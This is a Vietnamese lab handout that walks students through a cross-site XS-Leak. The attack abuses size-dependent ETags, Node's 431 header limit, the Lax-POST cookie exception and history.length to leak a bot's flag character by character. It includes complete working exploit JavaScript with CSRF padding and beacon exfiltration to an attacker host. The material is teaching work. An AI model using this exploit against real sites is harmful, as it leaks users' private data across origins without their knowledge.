# CP2 — Leak flag cross-site qua oracle 431 (khai thác)

## Sinh viên học được gì

- Cách biến chênh lệch **1 byte** của ETag (CP1) thành một **oracle nhị phân** đọc được từ `attacker.test`, mà **không** đọc bất kỳ header/body nào của victim.
- Vì sao cần **cross-site thật** + ngoại lệ **SameSite=Lax-cho-POST-2-phút**: nếu attacker cùng site, hoặc không CSRF được, chuỗi này sập.
- Cách tự dựng exploit từ skeleton và **tự chứng minh** bằng flag rò ra, không tin miệng.

Kết thúc CP2 bạn phải trả lời được: *"attacker suy ra 431-hay-không bằng cách nào khi không đọc được response, và vì sao điều đó chỉ chạy được khi cross-site?"*

---

## 1. Xác nhận lỗ hổng — điều kiện nào khiến oracle chạy được

Thứ cần xác nhận: **kích thước response phụ thuộc trạng thái riêng tư (note flag) có thể bị đọc gián tiếp từ site khác**. Bốn điều kiện phải đồng thời đúng, mỗi cái neo vào một chỗ:

| Điều kiện | Ở đâu | Vì sao cần |
| --- | --- | --- |
| ETag phụ thuộc kích thước | `victim/index.js` (ETag mặc định) | Primitive từ CP1: body qua `0x1000` → `If-None-Match` dài thêm 1 byte |
| Cross-site thật | `infra/dns/Corefile`: `attacker.test` ≠ `victim.test` | SameSite mới có nghĩa; nếu cùng site, oracle này vô nghĩa (bản lab cũ sai ở đây) |
| Cookie Lax + ngoại lệ Lax-POST-2min | `victim/index.js` (không set `sameSite`) | Điều hướng GET top-level mang cookie bot; CSRF `POST /new` mang cookie nếu cookie mới < 2 phút |
| Giới hạn header ~16 KiB | Node HTTP mặc định (victim) | Nhồi `pad` + `If-None-Match` dài thêm 1 byte → vượt giới hạn → **431** |

Vì sao chuỗi khớp: nếu ký tự đoán **đúng**, note flag khớp query → thêm 1 `<li>` → body vượt `0x1000` → `If-None-Match` dài thêm 1 byte → tại ngưỡng `pad` đã hiệu chỉnh, request vượt 16 KiB → **431**. Nếu **sai**, body nhỏ hơn → không vượt → **200/304**. Attacker phân biệt 431/200 mà **không đọc response** — bằng `history.length` (đọc được cross-origin).

Chuẩn bị:

```bash
cd lab/lab06-etag-length-leak
docker compose up -d            # cả stack: dns, web, attacker, bot, browser
docker compose ps              # chờ tất cả healthy
```

> **Nộp URL cho bot trong GUI.** Mở `https://127.0.0.1:3001` → điều hướng
> `http://bot.test:1337/` → nhập URL exploit → **Report**. Bot mở một
> `browserContext` cô lập, tạo flag note trong session của **chính nó**, rồi ghé URL
> bạn nộp và chạy JS exploit trong ~60s (rate-limit 3/phút).

---

## 2. Payload — exploit dựng gì và vì sao chui qua được

```text
# trong GUI, nộp cho bot:
http://attacker.test/?known=FLAG{
```

Trang exploit (`attacker/public/index.html`) chạy trong browser bot. Nó **không** là chuỗi ma thuật — là chuỗi thao tác đúng cơ chế, mỗi bước có lý do:

1. **`prepare(prefix)`** — CSRF `POST /new` tạo note đệm để nhồi **response** search khớp `prefix` tới sát `0x1000`. Khai thác ngoại lệ Lax-POST-2min (cookie flag của bot vừa tạo < 2 phút) nên POST cross-site vẫn mang cookie bot.
2. **`pad` query** — phình **request** (URL) tới sát giới hạn header Node.
3. **`got431(prefix, padLength)`** — điều hướng cửa sổ đo tới victim **2 lần** (lần 2 gửi `If-None-Match`), rồi về `about:blank`, đọc `history.length`. Điều hướng thất bại (431) **không** tạo history entry → `diff===2`; thành công → `diff===3`.
4. **`getThreshold()`** — binary search ngưỡng `pad` bằng baseline `known+"X"` ("X" không thể là ký tự flag `[a-z_]`) → ngưỡng nền không có đóng góp của flag.
5. **Vòng lặp** — tại ngưỡng đó, thử từng ký tự; ký tự nào gây 431 là ký tự flag; `sendBeacon("/leak", known)`; lặp tới hết → `sendBeacon("/flag", known+"}")`.

Vì sao có tác dụng: victim bật ETag phụ thuộc kích thước và cookie Lax; attacker chỉ **dùng đúng các cơ chế đó** từ một site khác. Không đọc response — chỉ đọc `history.length` của cửa sổ mình mở.

Output mong đợi (theo dõi `docker compose logs -f attacker`):

```text
{ known: 'FLAG{l' }
{ known: 'FLAG{lu' }
...
{ flag: 'FLAG{lumiose_city}' }
```

> **`attacker/public/index.html` là skeleton bạn phải hoàn thành.** Bốn block
> `TODO(cp2) B1..B4` đang ném lỗi; chạy skeleton (nộp `http://attacker.test/?known=FLAG{`)
> sẽ **không rò gì**. Tự viết từ gợi ý; kẹt thì xem "Đáp án" dưới đây, dán vào,
> `docker compose build attacker && docker compose up -d attacker`, rồi Report lại.
> Muốn đối chiếu bản chạy sẵn: nộp `http://attacker.test/solution?known=FLAG{`
> (hoặc `AUTO_REPORT=1 EXPLOIT_PATH=/solution docker compose up -d --force-recreate attacker`).
> `createNote` được để sẵn làm ví dụ mẫu — học nó để viết `prepare`.

### Đáp án — các block của CP2

Nguồn đầy đủ: `attacker/public/index.solution.html`.

**B1 — `prepare` (nhồi response tới sát `0x1000`):**

```js
const initialLen = 2496;                                 // body rỗng (đo /?query=<no-match>)
const part = "\n        <li>" + "</li>\n      ";          // wrapper mỗi note
const prepared = new Set();
const prepare = async (prefix) => {
  if (prepared.has(prefix)) return;                       // chỉ nhồi 1 lần/prefix
  prepared.add(prefix);
  let len = initialLen;
  while (16 ** 3 - len - part.length - 1 > 0) {           // tới sát 0x1000
    const note = prefix.padEnd(Math.min(1024, 16 ** 3 - len - part.length - 1), "*");
    len += note.length + part.length;
    await createNote(note);                               // CSRF POST /new (Lax-POST-2min)
  }
};
```

**B2 — `got431` (oracle qua `history.length`):**

```js
const got431 = async (prefix, padLength) => {
  await prepare(prefix);
  const nonce = (Math.random() + "").padEnd(20, "0");
  const url = getUrl(prefix, padLength, nonce);
  const len1 = win.history.length;
  win.location = url;      await sleep(100);              // nav 1: 200 + cache ETag
  win.location = url;      await sleep(100);              // nav 2: gửi If-None-Match
  win.location = "about:blank"; await sleep(100);
  const len2 = win.history.length;
  const diff = len2 - len1;                               // 431 => 2 ; 200 => 3
  if (len2 > 45) { win.close(); win = open("about:blank"); await sleep(100); } // cap 50
  debug({ prefix, len1, len2, diff });
  return diff === 2;
};
```

**B3 — `getThreshold` (binary search ngưỡng pad, baseline `known+"X"`):**

```js
let left = 10000, right = 18000;
const getThreshold = async () => {
  left -= 50;
  while (right - left > 1) {
    const mid = (right + left) >> 1;
    if (await got431(known + "X", mid)) right = mid;      // "X" không là ký tự flag
    else left = mid;
  }
  return left;
};
```

**B4 — vòng lặp chính (rò từng ký tự):**

```js
async function run() {
  while (true) {
    const threshold = await getThreshold();
    debug({ length: known.length, threshold });
    let exists = false;
    for (const c of CHARS) {
      if (await got431(known + c, threshold)) {            // ký tự gây 431 = ký tự flag
        known += c; exists = true;
        navigator.sendBeacon("/leak", known);
        break;
      }
    }
    if (!exists) break;
  }
  navigator.sendBeacon("/flag", known + "}");
}
run();
```

---

## 3. Kết quả — nhìn vào log/flag và nó chứng minh điều gì

Bằng chứng end-to-end nằm ở log attacker (`docker compose logs attacker`):

| Kiểm tra | PASS cần thấy | Chứng minh điều gì |
| --- | --- | --- |
| Bot ghé URL exploit | `start/end: http://attacker.test/...` | bot chạy JS attacker cross-site |
| Beacon `/leak` tiến dần | `{ known: 'FLAG{l' }` → `…lum…` | oracle 431/200 phân loại đúng từng ký tự |
| Beacon `/flag` | `{ flag: 'FLAG{lumiose_city}' }` | rò **toàn bộ** flag của bot |
| Skeleton chưa điền | **0** beacon `/leak` | đúng: skeleton ném TODO, không rò |

**Đối chứng để thấy điểm khác biệt:**

- **Cùng site** (bản lab cũ `localhost:5006` vs `:5106`): SameSite không phân biệt → mọi cookie tự do → mất luôn bài toán "làm sao mang session bot"; đồng thời không tái hiện được ràng buộc thực tế. Cross-site mới đúng mô hình đe dọa.
- **Không CSRF được** (ví dụ `sameSite: 'strict'` hoặc token chống CSRF): `prepare` không tạo được note đệm trong session bot → không nhồi response tới ranh giới → oracle vô hiệu.
- **Không có validator phụ thuộc kích thước** (`no-store`/tắt ETag): lần nav 2 không gửi `If-None-Match` → không có chênh 1 byte → không 431. (Đây là hướng vá — plan riêng.)

**Ý nghĩa an ninh + tàng hình.** Attacker **không** đọc được response body, headers, status, ETag, Content-Length của victim. Nó chỉ quan sát `history.length` của cửa sổ **mình** mở và suy ra 431/200. Đó là XS-Leak: rò trạng thái riêng tư (một note bí mật có tồn tại/khớp hay không) qua hiệu ứng phụ của browser, không phá Same-Origin Policy. Một bộ giám sát phía victim chỉ thấy các request search bình thường — không thấy "cuộc rò từng ký tự" đang diễn ra từ site khác.

---

## Bài nộp và kết luận

Nộp: log attacker cho thấy chuỗi `{ known: … }` tiến dần tới `{ flag: 'FLAG{…}' }`; xác nhận skeleton chưa điền **không** rò gì; kèm một câu kết **giải thích tại sao**: chênh lệch 1 byte của `If-None-Match` (do body vượt `0x1000` khi ký tự đoán đúng) đẩy request qua giới hạn header Node thành **431**, và attacker đọc được 431-hay-không qua `history.length` cross-origin — chỉ khả thi vì cross-site thật + cookie Lax mang được session bot, chứ attacker không hề đọc response của victim.
